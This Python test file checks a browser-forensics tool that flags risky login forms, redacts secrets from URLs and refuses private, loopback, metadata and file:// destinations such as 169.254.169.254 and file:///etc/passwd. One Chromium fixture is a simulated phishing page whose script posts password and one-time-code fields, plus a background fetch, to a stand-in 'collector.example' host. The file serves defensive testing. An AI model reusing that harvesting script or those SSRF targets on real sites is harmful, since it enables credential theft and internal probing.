"""Pure policy tests and actual Chromium tests with no external network traffic.

Run from phase1_backend:
    .venv\Scripts\python.exe -m unittest discover -s tests -p test_browser_forensics.py -v
"""
import base64
import io
import json
import socket
from types import SimpleNamespace
import unittest
from unittest.mock import patch

import browser_forensics as bf


class ForensicsPolicyTests(unittest.TestCase):
    def test_url_redaction_removes_credentials_query_values_and_fragment(self):
        raw = "https://user:password@ExAmple.com:443/account/login?token=TOP_SECRET&next=%2Fprivate#PASSWORD"
        clean = bf.sanitize_url(raw)
        self.assertEqual(clean, "https://example.com/account/login?token=[REDACTED]&next=[REDACTED]")
        for secret in ("user", "password", "TOP_SECRET", "private", "PASSWORD"):
            self.assertNotIn(secret, clean)
        self.assertEqual(bf.sanitize_url("https://[2606:4700:4700::1111]:8443/a?unexpected%20key=secret"),
                         "https://[2606:4700:4700::1111]:8443/a?redacted_key=[REDACTED]")
        self.assertIsNone(bf.sanitize_url("javascript:alert(1)"))

    def test_private_and_non_http_destinations_fail_closed(self):
        for url in ("http://127.0.0.1/", "http://10.1.2.3/", "http://169.254.169.254/", "http://[::1]/",
                    "http://[::ffff:127.0.0.1]/", "http://localhost/", "http://router.local/", "file:///etc/passwd",
                    "https://a:b@example.com/", "https://example.com:99999/", "https://example.com/a\nsecret"):
            with self.subTest(url=url):
                self.assertFalse(bf._check_url(url)[0])
        self.assertTrue(bf._check_url("https://8.8.8.8/")[0])

    def test_dns_mixed_public_private_answers_are_rejected(self):
        def answers(host, port, **kwargs):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (address, port))
                    for address in ("8.8.8.8", "192.168.1.2")]
        self.assertEqual(bf._check_url("https://mixed.example/", answers), (False, "private_address_blocked"))
        self.assertEqual(bf._check_url("https://public.example/", lambda *a, **k: [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("8.8.8.8", 443))]), (True, "public_address"))

    def test_sensitive_categories_are_metadata_only_and_do_not_match_shipping(self):
        self.assertEqual(bf._sensitive_categories({"type": "password"}), ["password"])
        self.assertEqual(bf._sensitive_categories({"autocomplete": "one-time-code", "value": "ignored"}), ["otp"])
        self.assertEqual(bf._sensitive_categories({"name": "shipping_address"}), [])
        self.assertEqual(bf._sensitive_categories({"name": "verificationCode"}), ["otp"])
        self.assertEqual(bf._sensitive_categories({"autocomplete": "cc-number cc-csc"}), ["card_number", "card_security_code"])

    def test_cross_origin_is_review_evidence_and_not_phishing_verdict(self):
        form, findings = bf._form_evidence({"action": "https://identity.example/auth?token=secret", "method": "post",
                                           "controls": [{"type": "password"}]}, "https://shop.example/login")
        self.assertTrue(form["crossOrigin"])
        self.assertFalse(form["insecureTransport"])
        self.assertEqual(form["method"], "POST")
        self.assertEqual(findings[0]["severity"], "MEDIUM")
        self.assertIn("Legitimate SSO", findings[0]["summary"])
        self.assertNotIn("secret", json.dumps((form, findings)))
        self.assertNotIn("verdict", form)

    def test_http_get_sensitive_action_flags_declared_transport_and_url_exposure(self):
        form, findings = bf._form_evidence({"action": "http://shop.example/save", "method": "get",
                                           "controls": [{"type": "password"}]}, "https://shop.example/login")
        self.assertTrue(form["insecureTransport"])
        self.assertEqual({item["code"] for item in findings},
                         {"SENSITIVE_FORM_HTTP", "SENSITIVE_FORM_GET", "CROSS_ORIGIN_SENSITIVE_FORM"})
        severities = {item["code"]: item["severity"] for item in findings}
        self.assertEqual(severities["SENSITIVE_FORM_HTTP"], "HIGH")
        self.assertEqual(severities["SENSITIVE_FORM_GET"], "HIGH")
        self.assertTrue(all("No submission was performed" in item["evidence"] for item in findings))

    def test_email_get_severity_depends_on_destination(self):
        scenarios = (
            ("https://shop.example/signup", {"SENSITIVE_FORM_GET": "INFO"}),
            ("https://other.example/signup", {
                "SENSITIVE_FORM_GET": "MEDIUM", "CROSS_ORIGIN_SENSITIVE_FORM": "MEDIUM",
            }),
            ("http://shop.example/signup", {
                "SENSITIVE_FORM_HTTP": "MEDIUM", "SENSITIVE_FORM_GET": "MEDIUM",
                "CROSS_ORIGIN_SENSITIVE_FORM": "MEDIUM",
            }),
        )
        for target, severities in scenarios:
            with self.subTest(target=target):
                form, findings = bf._form_evidence({
                    "action": target, "method": "get", "controls": [{"type": "email"}],
                }, "https://shop.example/")
                self.assertEqual(form["sensitiveFields"], ["email"])
                self.assertEqual({item["code"]: item["severity"] for item in findings}, severities)

    def test_unassociated_controls_do_not_invent_a_submission_target(self):
        form, findings = bf._form_evidence({"unassociated": True, "controls": [{"type": "password"}]}, "https://shop.example/")
        self.assertIsNone(form["actionUrl"])
        self.assertIsNone(form["actionHost"])
        self.assertEqual(form["method"], "UNKNOWN")
        self.assertEqual(findings[0]["code"], "UNKNOWN_SENSITIVE_DESTINATION")

    def test_production_entry_point_has_no_fixture_or_guard_argument(self):
        import inspect
        self.assertEqual(list(inspect.signature(bf.inspect_page).parameters), ["url"])
        result = bf.inspect_page("http://127.0.0.1/")
        self.assertEqual(result["status"], "UNAVAILABLE")
        self.assertEqual(result["forms"], [])
        self.assertIsNone(result["screenshotBase64"])

    def test_cli_accepts_bounded_escaped_unicode_without_truncation(self):
        url = "https://example.com/" + "é" * 6000
        incoming = json.dumps({"url": url}).encode("utf-8")
        self.assertGreater(len(incoming), 16_385)
        output = io.StringIO()
        with patch.object(bf.sys, "stdin", SimpleNamespace(buffer=io.BytesIO(incoming))), \
                patch.object(bf.sys, "stdout", output), \
                patch.object(bf, "inspect_page", return_value=bf._empty_result(url)) as inspect:
            bf._main()
        inspect.assert_called_once_with(url)
        self.assertEqual(json.loads(output.getvalue())["status"], "UNAVAILABLE")

    def test_cli_rejects_oversized_input_without_browser(self):
        output = io.StringIO()
        with patch.object(bf.sys, "stdin", SimpleNamespace(buffer=io.BytesIO(b" " * 65_537))), \
                patch.object(bf.sys, "stdout", output), patch.object(bf, "inspect_page") as inspect:
            bf._main()
        inspect.assert_not_called()
        self.assertEqual(json.loads(output.getvalue())["status"], "UNAVAILABLE")


class ForensicsChromiumFixtureTests(unittest.TestCase):
    def test_javascript_forms_redirects_network_hosts_and_post_block(self):
        transported = []
        fixtures = {
            "https://entry.example/start?token=TOP_SECRET": {"status": 302, "headers": {
                "location": "https://page.example/login?session=SESSION_SECRET"}},
            "https://page.example/login?session=SESSION_SECRET": {"headers": {"content-type": "text/html"}, "body": """<!doctype html>
                <html><head><title>Controlled forensic fixture</title></head><body style="background:#daeaf5">
                <h1>Controlled login fixture</h1><img src="https://assets.example/icon.svg">
                <script>
                setTimeout(() => {
                  const form = document.createElement('form');
                  form.method='post'; form.action='https://collector.example/collect?token=FORM_SECRET';
                  form.innerHTML='<input type="password" name="password"><input autocomplete="one-time-code" name="otp"><button type="submit" formaction="http://alternate.example/save?key=OVERRIDE_SECRET">Continue</button>';
                  document.body.appendChild(form);
                  const unassociated = document.createElement('input'); unassociated.type='password';
                  document.body.appendChild(unassociated);
                  fetch('https://collector.example/background', {method:'POST',body:'NEVER_FORWARDED'}).catch(()=>{});
                }, 60);
                </script></body></html>"""},
            "https://assets.example/icon.svg": {"headers": {"content-type": "image/svg+xml"}, "body": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10" fill="blue"/></svg>'},
        }
        def transport(url):
            transported.append(url)
            return fixtures.get(url)
        result = bf._inspect_with_browser("https://entry.example/start?token=TOP_SECRET", _fixture_transport=transport)
        self.assertIn(result["status"], {"COMPLETE", "PARTIAL"}, result["limitations"])
        self.assertEqual(result["pageTitle"], "Controlled forensic fixture")
        self.assertEqual(result["finalUrl"], "https://page.example/login?session=[REDACTED]")
        self.assertEqual(len(result["forms"]), 3, result)
        by_host = {form["actionHost"]: form for form in result["forms"]}
        self.assertEqual(by_host["collector.example"]["sensitiveFields"], ["otp", "password"])
        self.assertTrue(by_host["collector.example"]["crossOrigin"])
        self.assertTrue(by_host["alternate.example"]["insecureTransport"])
        self.assertEqual(by_host[None]["method"], "UNKNOWN")
        self.assertEqual(result["navigations"][0]["status"], 302)
        self.assertTrue(any(item["kind"] == "http_redirect" and item["status"] == 200 for item in result["navigations"]), result["navigations"])
        self.assertTrue({"entry.example", "page.example", "assets.example", "collector.example"}.issubset({item["host"] for item in result["networkHosts"]}))
        self.assertNotIn("https://collector.example/background", transported)
        self.assertFalse(any("/collect" in url or "/save" in url for url in transported))
        self.assertTrue(any("non_get_head=1" in item["evidence"] for item in result["findings"]))
        self.assertTrue(base64.b64decode(result["screenshotBase64"]).startswith(b"\x89PNG\r\n\x1a\n"))
        safe_json = json.dumps({key: value for key, value in result.items() if key != "screenshotBase64"})
        for secret in ("TOP_SECRET", "SESSION_SECRET", "FORM_SECRET", "OVERRIDE_SECRET", "NEVER_FORWARDED"):
            self.assertNotIn(secret, safe_json)
        self.assertNotIn("verdict", result)

    def test_redirect_to_private_destination_is_not_fetched(self):
        transported = []
        def transport(url):
            transported.append(url)
            return {"status": 302, "headers": {"location": "http://127.0.0.1/private"}}
        result = bf._inspect_with_browser("https://entry.example/private-redirect", _fixture_transport=transport)
        self.assertEqual(transported, ["https://entry.example/private-redirect"])
        self.assertEqual(result["status"], "UNAVAILABLE")
        self.assertIn("did not load a page", result["detail"])
        self.assertIsNone(result["screenshotBase64"])
        self.assertTrue(any("redirect_" in item["evidence"] for item in result["findings"]))

    def test_http_error_page_is_labeled_partial(self):
        result = bf._inspect_with_browser("https://entry.example/unavailable", _fixture_transport=lambda url: {
            "status": 503, "headers": {"content-type": "text/html"},
            "body": "<title>Service unavailable</title><p>Try again later.</p>",
        })
        self.assertEqual(result["status"], "PARTIAL")
        self.assertTrue(result["screenshotBase64"])
        self.assertTrue(any("HTTP 503" in item for item in result["limitations"]))


if __name__ == "__main__":
    unittest.main()
